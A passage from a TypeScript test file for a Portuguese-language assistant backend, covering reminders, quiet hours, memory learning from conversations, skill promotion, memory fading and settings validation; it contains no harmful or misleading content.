    const s = await json(call("/api/device/status", { token: gadget.token, body: { version: "0.3.4" } }));
    expect(s.messages.some((m: any) => m.quiet)).toBe(true);
  });

  test("quiet hours hold only its own", async () => {
    const h = new Date().getUTCHours();
    await api("", "PATCH", { timeZone: "UTC", quietFrom: h, quietTo: (h + 2) % 24 });
    const past = new Date(Date.now() - 1000);
    await db.insert(reminder).values([{ userId: owner, startsAt: past, nextAt: past, text: "ideia", own: true }, { userId: owner, startsAt: past, nextAt: past, text: "pedido" }]);
    await reminders();
    expect((await cards()).map((c) => [c.body, c.quiet]).sort()).toEqual([["ideia", true], ["pedido", false]]);
    await api("", "PATCH", { timeZone: "America/Sao_Paulo" });
  });

  test("something to do at an hour becomes a work, and the day's summary comes once, only when turned on", async () => {
    const past = new Date(Date.now() - 1000);
    await db.insert(reminder).values({ userId: owner, startsAt: past, nextAt: past, text: "Diga o tempo de hoje", act: true });
    await reminders();
    expect((await json(api("/works"))).works[0]).toMatchObject({ request: "Diga o tempo de hoje", own: false });
    await db.delete(work);
    const at = atLocal("2099-05-05T09:30", "America/Sao_Paulo")!;
    await daily(on, at);
    expect((await db.select().from(work)).length).toBe(0);
    await api("", "PATCH", { day: true, dayHour: 9 });
    await daily(on, at);
    await daily(on, at);
    expect((await db.select().from(work)).map((w) => [w.title, w.own])).toEqual([["Resumo do dia", true]]);
  });

  test("the owner sets and erases a reminder in the dashboard", async () => {
    expect((await api("/reminders", "POST", { text: "Dentista", at: "2020-01-01T10:00" })).status).toBe(400);
    await api("/reminders", "POST", { text: "Dentista", at: "2099-01-01T10:00", repeat: "monthly" });
    const [r] = (await json(api("/reminders"))).reminders;
    expect(r).toMatchObject({ text: "Dentista", nextAt: "2099-01-01T13:00:00.000Z", repeat: "monthly" });
    expect((await api(`/reminders/${r.id}`, "DELETE")).status).toBe(200);
    expect((await api(`/reminders/${r.id}`, "DELETE")).status).toBe(404);
  });
});

const learnNow = async () => {
  await db.update(brainJob).set({ runAt: new Date(0) }).where(eq(brainJob.what, "learn"));
  await doJobs(on);
};
describe("learning", () => {
  const teach = (answer: unknown) => brain.json.push({ has: "You judge", answer: (b: any) => (b.messages[1].content.includes('"any"') ? { any: true } : { end: "done" }) }, { has: "what is worth keeping", answer });

  test("after a talk it learns, only from words that were really said", async () => {
    step("Combinado.");
    await said("Pode me chamar de Bia, e responde curto");
    teach({ items: [
      { kind: "preference", subject: "tamanho das respostas", text: "Prefere respostas curtas.", from: "m1", quote: "responde curto" },
      { kind: "preference", subject: "idioma", text: "Prefere inglês.", from: "m1", quote: "fale em inglês" },
      { kind: "fact", subject: "nada", text: "Veio de lugar nenhum.", from: "m9" },
      { kind: "fact", subject: "nome", text: "Gosta de ser chamada de Bia.", from: "m1", quote: "me chamar de Bia" },
    ] });
    await learnNow();
    expect((await kept()).map((m) => m.text).sort()).toEqual(["Gosta de ser chamada de Bia.", "Prefere respostas curtas."]);
    const n = brain.asked.length;
    await learnNow(); // the same words are not read twice
    expect(brain.asked.length).toBe(n);
  });

  test("a correction counts against what the answer was made with", async () => {
    const m = await keep(owner, { kind: "fact", subject: "time", text: "Torce para o Sport.", by: "agent", trusted: true }, nobody, on);
    step("Você torce para o Sport.");
    await said("Qual é o meu time?");
    step("Desculpe!");
    await said("Não, está errado, é o Náutico");
    const [before] = await db.select().from(memory).where(eq(memory.id, m.id));
    teach({ items: [], corrected: ["m2"] });
    await learnNow();
    const [after] = await db.select().from(memory).where(eq(memory.id, m.id));
    expect(after!.relevance).toBeLessThan(before!.relevance);
    const s = await json(api("/score"));
    expect(s.all).toMatchObject({ answers: 2, wrong: 1 });
    expect(s.withMemory).toMatchObject({ wrong: 1 });
    expect(s.weeks.length).toBe(8);
  });

  test("said in two talks, a preference is offered as an instruction", async () => {
    const say = async (talk: string) => {
      const [t] = await db.insert(brainTurn).values({ userId: owner, talk, from: "person", text: "sem emoji", via: "talk" }).returning();
      return keep(owner, { kind: "preference", subject: "emoji", text: "Não quer emoji nas respostas.", by: "person", trusted: true, turnId: t!.id }, nobody, on, true);
    };
    await say("a");
    await say("a");
    expect((await json(api(""))).waiting.offers).toBe(0); // twice in one talk is once
    const { id } = await say("b");
    expect((await json(api(""))).waiting.offers).toBe(1);
    await api(`/memories/${id}/offer`, "POST", { accept: true });
    const b = await json(api(""));
    expect([b.instructions, b.waiting.offers]).toEqual(["Não quer emoji nas respostas.", 0]);
    await said("oi");
    expect(systemOf()).toContain("Não quer emoji");
  });

  test("a way that worked three times becomes a skill; the owner's own is not touched", async () => {
    const row = { userId: owner, kind: "how_to" as const, subject: "backup", text: "Para o backup, ligar o disco e rodar o script.", words: "backup disco script", by: "agent" as const, trusted: true };
    brain.json.push({ has: "Write a skill", answer: { name: "Fazer backup", description: "Quando pedirem o backup.", body: "1. Ligar o disco. 2. Rodar o script." } });
    const [once] = await db.insert(memory).values({ ...row, times: 2 }).returning();
    const b = await brainOf(owner), v = await voiceOf(owner);
    expect(await promote(b, v, on)).toBe(0);
    await db.update(memory).set({ times: 3 }).where(eq(memory.id, once!.id));
    expect(await promote(b, v, on)).toBe(1);
    const [s] = (await json(api("/skills"))).skills;
    expect(s).toMatchObject({ name: "Fazer backup", learned: true, locked: false });
    step({ use: [{ name: "use_skill", input: { name: "Fazer backup" } }] }, "Ligue o disco.");
    await said("Como faço o backup?");
    expect(systemOf()).toContain("Fazer backup: Quando pedirem o backup.");
    expect(asked().at(-1)!.body.messages.at(-1).content).toContain("Ligar o disco");
    await api(`/skills/${s.id}`, "PATCH", { body: "1. Só o disco novo.", locked: true });
    await db.insert(memory).values({ ...row, times: 5 });
    expect(await promote(b, v, on)).toBe(0); // locked
    await api(`/skills/${s.id}`, "PATCH", { undo: true });
    expect((await json(api("/skills"))).skills[0].body).toContain("Rodar o script");
    expect((await api("/skills", "POST", { name: "Fazer backup", description: "outra coisa", body: "outra coisa aqui" })).status).toBe(409);
  });

  test("once a day what is not used fades; what the person said stays", async () => {
    const old = new Date(Date.now() - 40 * 86_400_000), row = { userId: owner, kind: "fact" as const, subject: "x", words: "x", createdAt: old, updatedAt: old };
    await db.insert(memory).values([
      { ...row, text: "dito pela pessoa", by: "person", trusted: true, relevance: 0.05 },
      { ...row, text: "achado sozinho", by: "agent", trusted: true, relevance: 0.05 },
      { ...row, text: "de uma página", by: "agent", trusted: false, relevance: 0.9 },
      { ...row, text: "usado ontem", by: "agent", trusted: true, relevance: 0.05, usedAt: new Date(Date.now() - 86_400_000) },
      { ...row, text: "esquecido", by: "person", trusted: true, state: "forgotten" },
    ]);
    await db.insert(skill).values([{ id: "s1", userId: owner, name: "velha", description: "d", body: "b", learned: true, createdAt: old }, { id: "s2", userId: owner, name: "minha", description: "d", body: "b", learned: false, createdAt: old }]);
    await tidy(await brainOf(owner), on);
    expect((await kept()).map((m) => [m.text, m.state]).sort()).toEqual([["achado sozinho", "archived"], ["de uma página", "archived"], ["dito pela pessoa", "active"], ["usado ontem", "active"]]);
    expect((await json(api("/skills"))).skills.map((s: any) => [s.name, s.state])).toEqual([["minha", "active"], ["velha", "archived"]]);
  });

  test("a thumb weighs what the answer was made with, and can be taken back", async () => {
    const m = await keep(owner, { kind: "fact", subject: "chá", text: "Gosta de chá verde.", by: "person", trusted: true }, nobody, on);
    await said("Que chá eu gosto?");
    const relevance = async () => (await db.select().from(memory).where(eq(memory.id, m.id)))[0]!.relevance;
    const start = await relevance(), t = (await json(api("/turns"))).turns[0];
    expect(t.memories).toEqual([{ id: m.id, text: "Gosta de chá verde." }]);
    await api(`/turns/${t.id}`, "PATCH", { good: false });
    expect(await relevance()).toBeCloseTo(start - 0.15, 4);
    await api(`/turns/${t.id}`, "PATCH", { good: null });
    expect(await relevance()).toBeCloseTo(start, 4);
  });
});

test("the settings refuse what makes no sense", async () => {
  for (const bad of [{ timeZone: "Marte/Olympus" }, { quietFrom: 24 }, { soundsPerDay: -1 }, { other: 1 }, {}]) expect((await api("", "PATCH", bad)).status).toBe(400);
  expect((await json(api("", "PATCH", { quietFrom: 23, soundsPerDay: 0 }))).soundsPerDay).toBe(0);
});
